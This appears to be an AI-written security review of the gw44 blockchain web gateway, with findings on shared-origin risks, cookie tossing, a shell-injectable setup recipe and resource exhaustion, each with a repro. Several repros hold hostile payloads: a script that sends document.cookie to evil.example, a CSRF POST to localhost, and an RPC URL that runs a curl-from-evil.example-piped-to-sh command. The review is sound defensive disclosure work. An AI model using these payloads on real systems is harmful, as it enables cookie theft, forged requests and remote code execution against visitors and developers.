# gw44 gateway: security review, Opus leg

**What I could not run:** nothing was executed. There is no browser, no `node_modules`, no network,
and the tree I was given has no tests, so every claim below comes from reading the 17 scoped files.
Browser behaviour that a finding depends on (cookie scoping, how `fetch()` treats URLs that carry
credentials, `document.write` script execution, `JSON.parse` heap cost) is stated from platform
semantics, not observed. The tree was left as I found it.

## Severity scale

| Severity | Meaning |
|---|---|
| **Critical** | Any visitor or URL can reach a contract the build did not configure, or can run chosen script in an origin belonging to someone else, with nothing else required. |
| **High** | The same kind of compromise across contracts, origins or sites, needing only conditions that ordinary deployments meet. |
| **Medium** | Compromise across a trust boundary that the project creates by configuration or deployment choice (a hostile or compromised contract placed beside others, a shared registrable domain), or a denial of service that reaches beyond the hostile party's own pages. |
| **Low** | Needs hostile or careless build input, applies only to loopback/dev use, leaks data to a party already in the trust path, or is an availability problem confined to the hostile party's own pages. |
| **Info** | Correctness or defence-in-depth issue with no demonstrated security effect, or a known design property recorded so the rollup can line it up with the other leg. |

No finding reached Critical or High. The surfaces I checked and found no defect in are listed after
the findings, so the rollup can tell "looked at, nothing found" apart from "not looked at".

---

## Findings

### F1 — Several-chains shape: every chain's contract is active content in one shared origin
**Medium** · `src/core/target.ts:195-226` (and the acknowledgement at `src/core/target.ts:21-29`),
`src/core/resolve.ts:76-87`

`pinnedTarget` tells chains apart only by the first path segment, and `request()` lets a contract
choose any printable `content-type` (`resolve.ts:83`). Any configured chain's contract can therefore
serve `text/html` or `image/svg+xml` that runs script in the origin every other chain uses. That
origin has one `localStorage`/IndexedDB/Cache/cookie jar, one service-worker registration, one set of
granted permissions (wallet connection through EIP-1193, notifications, camera and others), and a
root CSP of `frame-ancestors 'self'` that *allows* the other chain to frame the root and, because the
two are same-origin, to script into the framed document. The safety of the whole project is set by
the weakest key or upgrade path among its configured chains. The typical weak one is a testnet
deployment beside a mainnet one.

Specifically, a compromised chain B can:
- read and rewrite chain A's persisted app state (`localStorage`, IndexedDB);
- frame `/A/`, which the root's `frame-ancestors 'self'` permits, and read or modify its DOM directly,
  capturing what the visitor types into the trusted app;
- use a wallet connection the visitor granted to the origin while on chain A, and request signatures
  under the same origin shown in the wallet prompt;
- call `navigator.serviceWorker.getRegistration()` then `.unregister()` for every chain (availability
  only: the next navigation re-registers);
- write `gw44:boot` in `sessionStorage` (see F9).

The code comment documents this. I report it anyway because the prompt asks what the shape allows,
and because nothing in the build warns the deployer at configuration time (`tools/build.ts:51-64`
accepts any mix of chains silently).

**Repro:** `gw44.json` = `{"default":"1","contracts":{"1":"0xA…","11155111":"0xB…"}}`. 0xB's
`request(["x"],[])` returns `(200, "<iframe src=/1/ onload=\"alert(this.contentDocument.body.innerHTML+localStorage.length)\">", [["content-type","text/html"]])`.
Visiting `https://project.example/11155111/x` reads chain 1's DOM and storage.

---

### F2 — Unpinned host form: every contract shares a site with every other and with the base domain
**Medium** · `src/core/target.ts:86-95` (the "any base" rule at `:78`)

The host form accepts `<address>.<chain>.<any base>` and checks nothing about the base. Each contract
gets its own *origin*, which is what the code comments rely on. But they all share one *site*
(registrable domain) with each other and with the deployment's parent domain, unless that domain is on
the Public Suffix List, and nothing in the code or the build requires or checks that. A hostile
contract's page is arbitrary script that the gateway serves on a subdomain of the project's domain.
From there it can:

- **toss cookies:** `document.cookie = "sid=attacker; Domain=gw.example; Path=/"` is accepted and sent
  to every sibling contract origin and to the apex. Any contract app that reads `document.cookie`
  gets planted values. If the base is the project's main domain (`0x….1.example.com` beside
  `app.example.com`), this becomes session fixation or cookie shadowing against the project's real
  services;
- **defeat SameSite:** requests that the hostile page sends to `api.gw.example` or `app.example.com`
  are same-site, so `SameSite=Lax/Strict` cookies go with them, which opens CSRF against any service
  under the base;
- **share a renderer process:** site isolation is per site, so a hostile contract's process can hold
  other contracts' cross-origin data, which matters for Spectre-class reads;
- **use `document.domain`:** in engines that still honour it (Firefox, Safari), two contract pages
  that both set `document.domain = "gw.example"` become mutually scriptable. This needs the victim to
  opt in, so it is minor.

**Repro:** `https://0x<evil>.1.gw.example/` where 0x<evil>'s `html()` returns
`<script>document.cookie="session=x; Domain=gw.example; Path=/; Max-Age=31536000"</script>`. Every
`*.gw.example` origin, contract or not, then receives `session=x`.

---

### F3 — Loopback path form runs any contract's script on `http://localhost:<port>`, which shares cookies with every local dev server
**Low** · `src/core/target.ts:97-104`, `src/core/target.ts:57-64`

The path form puts every contract in one loopback origin. The code comment acknowledges this and
limits the form to loopback. What it misses is that the loopback origin is not just "the gateway's":
cookies ignore the port, so `localhost:8080` sees every non-`HttpOnly` cookie set by any server on
`localhost:*`, can set cookies for `localhost` that every local server then receives, and is same-site
with all of them, so SameSite does not stop it from sending state-changing requests. Ports are also
reused across projects, so the origin's `localStorage` may hold a previous project's tokens. A
developer who opens an untrusted contract through `make serve` (or similar) gives that contract all
of this. This parser ships in every unpinned bundle (`config.ts:23-25`). On a public host it is
inert, but every developer runs it.

**Repro:** `http://localhost:8080/1/0x<evil>/` where `html()` returns
`<script>fetch("http://localhost:3000/admin/delete",{method:"POST",credentials:"include",mode:"no-cors"});new Image().src="https://evil.example/?"+document.cookie</script>`.

---

### F4 — The chains file can compile a loopback (or LAN) endpoint into a public build, ahead of the real one
**Low** · `src/adapters/rpc/chains.ts:50`, `tools/build.ts:30,76`, `src/adapters/rpc/fetch.ts:85-92`

`parseChains` accepts `http:` for loopback hosts in every build, and any `https:` host including
private addresses. The build does not tell a dev chains file apart from a production one. If such an
endpoint ships and is listed first, every visitor's browser sends its `eth_call`s to *the visitor's
own machine* first. Whatever process listens there (a local node, a dev server, or malware with only
user privileges) then sees every contract and resource the visitor reads and supplies every document
the gateway serves. This is not the "endpoint lies" class the project already accepts: the deployer
did not choose the party behind that endpoint. The visitor's environment did. CORS preflight (JSON
content type) and Private Network Access narrow this in some browsers, but a local process that answers
the preflight gets through.

**Repro:** `chains.json` = `{"1":["http://127.0.0.1:8545","https://eth.example"]}` passes validation
and builds. A visitor running anything on port 8545 that answers CORS supplies the document at `/`.

---

### F5 — Build input reaches a shell command that the page tells people to paste; credential-bearing endpoints validate, then never work
**Low** · `src/core/recipe.ts:48-49`, `tools/build.ts:94`, `src/adapters/rpc/chains.ts:44-53`,
`src/adapters/rpc/fetch.ts:58`

`writeRecipe` puts the first endpoint of the default chain verbatim into two `cast … --rpc-url
${endpoint}` lines in the `<noscript>` block, which a visitor is told to run. `text()` escapes only
`& < >`, which makes it HTML-safe but not shell-safe. `parseChains` accepts any string that `new URL()`
parses, and the URL parser accepts `$`, `(`, `)`, `;`, `|`, backticks and spaces in a path (it
percent-encodes them in `href`, but the *original string* is what is stored and printed). A hostile or
templated chains file therefore puts a command into the published instructions.

The same validation accepts userinfo (`https://user:key@rpc.example/`). The Fetch standard's `Request`
constructor throws `TypeError` for a URL that carries credentials, so in every visitor's browser that
endpoint fails at once and is skipped by the bare `catch` at `fetch.ts:88-91`. Its credentials are
still published in both bundles (`build.ts:76`) and in the recipe text. More generally, any API key in
an endpoint URL is shipped to every visitor, and the build does not warn about it.

**Repro:** `chains.json` = `{"1":["https://rpc.example/$(curl${IFS}-s${IFS}evil.example|sh)"]}` with
`GW44_PIN=1:0x…` passes `parseChains` and produces `index.html` whose noscript text reads
`cast call 0x… 'html()(string)' --rpc-url https://rpc.example/$(curl${IFS}-s${IFS}evil.example|sh) --json | jq -j '.[0]'`.

---

### F6 — RPC response cap is per call only; `JSON.parse` of endpoint JSON multiplies it inside the shared worker
**Low** · `src/adapters/rpc/fetch.ts:20-36`, `src/adapters/rpc/fetch.ts:70-71`, `src/adapters/rpc/fetch.ts:54`

`readCapped` bounds one response at 16 MiB of decoded bytes. It does so after transport decompression,
which is good. Nothing else is bounded:

- **What gets parsed:** `JSON.parse(text)` runs before anything checks that the reply is an object
  with a string `result`. A body of 16 MiB made of `[[],[],[],…]` or `{"a":{},…}` becomes millions of
  heap objects, about an order of magnitude more heap than the cap suggests.
- **Copies on the success path:** even a legitimate 16 MiB result is held as an accumulated string
  (up to 32 MiB as UTF-16 if non-ASCII), the parsed `result` string, and 8 MiB of bytes from
  `hexToBytes`, all at the same time.
- **How many at once:** there is no concurrency limit, so a page with *N* subresources holds *N* of
  these in one service worker, and that worker serves every tab of the origin (every chain, in the
  several-chains shape).

A hostile or compromised endpoint can already serve a wrong document that exhausts memory itself, so
the incremental harm is limited. It is still a different failure: the worker crashes, which takes
down every open tab of the origin, before any document is chosen.

**Repro:** endpoint answers every `eth_call` with HTTP 200 and a 16,000,000-byte body
`{"jsonrpc":"2.0","id":1,"x":[` + `[],`×5,333,000 + `[]]}`. A contract page that loads 20 subresources
drives the worker past several GB.

---

### F7 — Failover always starts at endpoint 1 and remembers nothing, so one bad first endpoint costs every request a timeout or vetoes the rest
**Low** · `src/adapters/rpc/fetch.ts:85-92`, `src/adapters/rpc/fetch.ts:39-41`, `src/adapters/rpc/fetch.ts:69`

- **Stalls:** endpoints are tried in fixed order with no memory of failure. A first endpoint that
  accepts the connection and never answers (or trickles the body) holds *every* request, including
  each subresource, for `timeoutMs` (10 s) before endpoint 2 is tried, on every page load for as long
  as it misbehaves. With *n* endpoints that all stall, one call takes *n* × 10 s, and this is
  documented. With one stalled first endpoint, every call takes 10 s or more, which is not documented
  as a consequence.
- **Vetoes:** `isRevert` treats any JSON-RPC error whose `message` matches `/revert/i`, or any
  `code: 3`, as the contract's answer, and stops failover (`fetch.ts:89`). A broken first endpoint (for
  example a rate-limit message that mentions "reverted") turns every resource into a 404 while healthy
  endpoints are never asked.
- **Unread bodies:** a non-2xx response is thrown away at `fetch.ts:69` without `res.body.cancel()`.
  The connection and the stream stay open until the `AbortSignal.timeout` fires, so a misbehaving
  endpoint keeps up to 10 s × request-count sockets open.

**Repro:** first endpoint returns `HTTP 200 {"jsonrpc":"2.0","id":1,"error":{"code":-32005,"message":"request rate exceeded; reverted"}}`.
Every path is then a 404 "the contract does not serve this resource", although endpoint 2 is healthy.

---

### F8 — The visitor's query string goes to third-party RPC operators in calldata
**Low** · `src/core/target.ts:88,196`, `src/core/resolve.ts:68`, `src/core/abi.ts:98-101`

Every query parameter of every non-root URL is ABI-encoded into the `eth_call` that the first
endpoint (usually a commercial RPC provider) receives, along with the visitor's IP. That is the
ERC-5219 contract, but the consequence is not stated anywhere in the code: a contract app that uses
query strings for secrets (invite codes, magic-link tokens, OAuth `code`/`state` on a callback path)
hands them to the RPC operator's logs. `referrerPolicy: "no-referrer"` (`fetch.ts:65`) protects the
header, but the payload carries the data anyway. The root (`html()`) does not carry parameters.

**Repro:** `https://project.example/callback?code=SECRET` → `eth_call` data contains the ABI strings
`"code"` and `"SECRET"`.

---

### F9 — The reload loop guard assumes the boot page only runs uncontrolled; a document that carries the boot script loops forever
**Low** · `src/adapters/sw/boot.ts:27-36,85,101`, `src/adapters/sw/boot.ts:59-61`,
`src/adapters/sw/fallback.ts:77-90`

How the guard is built:
- **Sliding window:** `attempt()` restamps the timestamp on *every* boot, so the 10 s window is
  measured from the last attempt, not the first.
- **No exit once tripped:** once the count reaches `MAX_ATTEMPTS`, every later boot inside the window
  keeps it there and also restamps it.
- **No controller check:** nothing checks `navigator.serviceWorker.controller` before `register →
  ready → reload`.

**How a contract makes it loop:** suppose a contract's root document contains the boot script, for
example a contract whose `html()` returns the gateway's own `index.html`, or a project that copied the
shell. Under the worker, boot runs while controlled and reloads twice. The third run calls
`renderInline`, which `document.write`s the same document. Its inline boot script runs again in the
same window, finds the counter still tripped and freshly stamped, and calls `renderInline` again. That
is an unbounded loop of `eth_call` + `document.write` with no delay. The code comment at
`fallback.ts:72-73` says a document "cannot … drive it in a loop". This is a way to do exactly that,
although a contract can of course burn its own visitors' CPU directly.

**Honest-path case:** the window resets only if more than 10 s pass between attempts. A reload cycle
is at most 4 s register + 1 s purge + page load, so on a page load slower than about 5 s, with a
worker that becomes ready but does not control the reloaded page (DevTools "Bypass for network", or a
POST navigation per F10), the guard never trips and the page reloads indefinitely.

**Repro:** a contract whose `html()` returns the bytes of the built `dist/index.html`. Visiting `/`
reloads twice, then calls `eth_call html()` in a tight loop until the tab is closed.

---

### F10 — A non-GET navigation from a contract page falls through to the static host's boot page, which reloads (resubmits) it
**Info** · `src/adapters/sw/sw.ts:52`, `src/adapters/sw/boot.ts:85-101`

The worker passes non-GET/HEAD requests to the network. A `<form method=post action=/x>` in a
contract document therefore reaches the static host. Many hosts answer POST with 405, but hosts that
map unknown paths to `index.html` serve the boot shell. The shell runs with a controller present,
registers, and calls `location.reload()`, which reloads a POST navigation: the browser shows a
resubmission prompt, and the reload counts towards F9's guard.

**Repro:** contract page with `<form method=post action=/x><button>` on a host that answers POST with
the shell.

---

### F11 — The contract-header allowlist: what gets through, and one inert entry
**Info** · `src/core/resolve.ts:10-22,76-85`

CR/LF and non-ASCII are blocked by `HEADER_VALUE`, `content-encoding` is rejected unless it is
`identity`, `cache-control: no-store` and `nosniff` cannot be overridden, and there is no `Location`,
`Refresh`, `Set-Cookie`, `Link`, `Clear-Site-Data` or `Service-Worker-Allowed`. So a contract cannot
redirect off the origin, set cookies by header, or widen the worker's scope. What the allowlist *does*
let through:

- **`content-type`:** any printable value, unvalidated. This is what makes F1 possible, because any
  path a contract answers can be HTML, SVG or XSL that runs as active content.
- **`content-disposition`:** a contract can serve downloads (for example `attachment; filename=update.exe`)
  from the project's domain.
- **`access-control-allow-origin`:** inert. Fetch events for a cross-origin request go to the
  *requesting* page's worker, never this one, so a contract-set ACAO never reaches another origin. It
  is harmless, but whoever reads the list may assume the contract can open itself to cross-origin
  reads.

Sub-paths get no `frame-ancestors` unless the contract sets one (`resolve.ts:63` covers only the
root), so every `request()`-served page is frameable by default. This is documented.

---

### F12 — HEAD is answered with a body and a full `eth_call`; the `unnamed` branch drops the request
**Info** · `src/adapters/sw/sw.ts:28-31,35,52`

HEAD goes through `resolve`, which pays a full chain read, and `toResponse` attaches the body. The
`fetch(url)` at `sw.ts:35` builds a fresh GET from the URL alone, dropping method and headers. It is
unreachable today, because the listener already filtered on the same `targetOf`, but it would turn a
HEAD or conditional request into a plain GET if the two ever diverged.

---

### F13 — One contract, unboundedly many origins, in the unpinned host form
**Info** · `src/core/target.ts:87-95`

Only the first two labels are read. `0xa….1.gw.example.` (trailing dot), and `0xa….1.anything.gw.example`
on hosts with deeper wildcards, are distinct origins serving the same contract, each with fresh
storage and fresh permission state. A phishing page cannot impersonate a *different* contract this
way. It can make a lookalike origin for the same contract, with permissions the visitor has not yet
granted, which is minor.

---

## Surfaces examined with no defect found

- **Which contract a URL reaches:**
  - **Pinned shapes:** they never read the hostname. `config.ts:23-25` folds the shape at build time,
    so a pinned bundle carries no host-form or path-form parser.
  - **Single shape:** every path, including `/1/0x<other>/`, `/%2F`, `//` and
    `/gw44-sw.js`-lookalikes, is a resource of the one configured contract.
  - **Several-chains shape:** `Object.hasOwn` on the *decoded* first segment (`target.ts:217`), so
    `/%31/` is chain 1, `/1%2F/` is a 404, `/1/..%2F2/` is chain 1's resource `["../2",""]`, and
    `__proto__`/`constructor` cannot match.
  - **Unpinned build on a public host:** the path form returns `null` (`target.ts:97`), so the static
    host answers.
  - **Dot segments:** `%2e%2e` dot segments are normalised by the URL parser before `segments` runs.

  I found no URL that reaches an unconfigured contract.
- **Redirects:** every destination is `/` + a configured chain id + `/` + `search`
  (`target.ts:213,222`), or, on loopback only, the raw `pathname` + `/` + `search` (`target.ts:103`),
  whose first segment must decode to a non-empty chain id. So it cannot start `//`, and backslashes
  are normalised away. `sw.ts:37` resolves against the request URL, and `boot.ts:77` appends only
  `location.hash`. Neither can leave the origin or the configured prefix. A contract cannot set
  `Location`.
- **ABI decoder (`abi.ts:108-166`):**
  - every read is bounds-checked;
  - words above 2^48 are rejected;
  - sums stay below 2^53;
  - nothing is allocated from a claimed length (`subarray`);
  - the header count is capped at 64 and header text at 16 KiB before decoding;
  - status is range-checked in `resolve.ts:71`.

  No read past the end, and no allocation or loop bound set by the input.
- **Hex parsing (`abi.ts:40-50`):** linear, with the allocation bounded by the response cap.
- **Timeout:** `AbortSignal.timeout` is passed to `fetch`, so it also aborts the body read. No
  response is left unbounded in time.
- **Build substitution:**
  - **`define` values** are `JSON.stringify` output, so a string cannot break out.
  - **Inlined boot script:** `inlineBoot` escapes `</script` case-insensitively and `<!--`, which are
    the only two ways out of script data.
  - **`gw44-config`:** escapes every `<`.
  - **Recipe text:** escaped for HTML. It is inside `<noscript>`, which is raw text when scripting is
    on, and `<` is escaped, so `</noscript>` cannot appear.
  - **Markers:** they are replaced with function replacements, and in an order where no inserted text
    can contain a later marker.
  - **Config keys:** `parsePins`/`parseChains` reject unknown and `__proto__` keys.

  The only injection I found is the shell context of F5.
- **No-worker `document.write`:** it renders only (a) at top level, so the root's `frame-ancestors
  'self'` is honoured more strictly than required; (b) the root; (c) when there is no header the page
  cannot honour. The written document is the same origin and URL the worker would have served, so it
  gains nothing over the worker path. Error text is written via `textContent`. Contract-written
  `sessionStorage` can at most force an inline render (see F9 for the loop).
- **Fetch listener:**
  - cross-origin requests are left alone;
  - non-GET requests are left alone (see F10);
  - the worker's own path is reserved by its decoded form;
  - malformed escapes are answered with a 400 rather than passed to the host;
  - the worker script fetch and update bypass the handler, and the static host has no other
    JavaScript file, so a contract cannot get a script of its own registered as a worker on the
    origin.
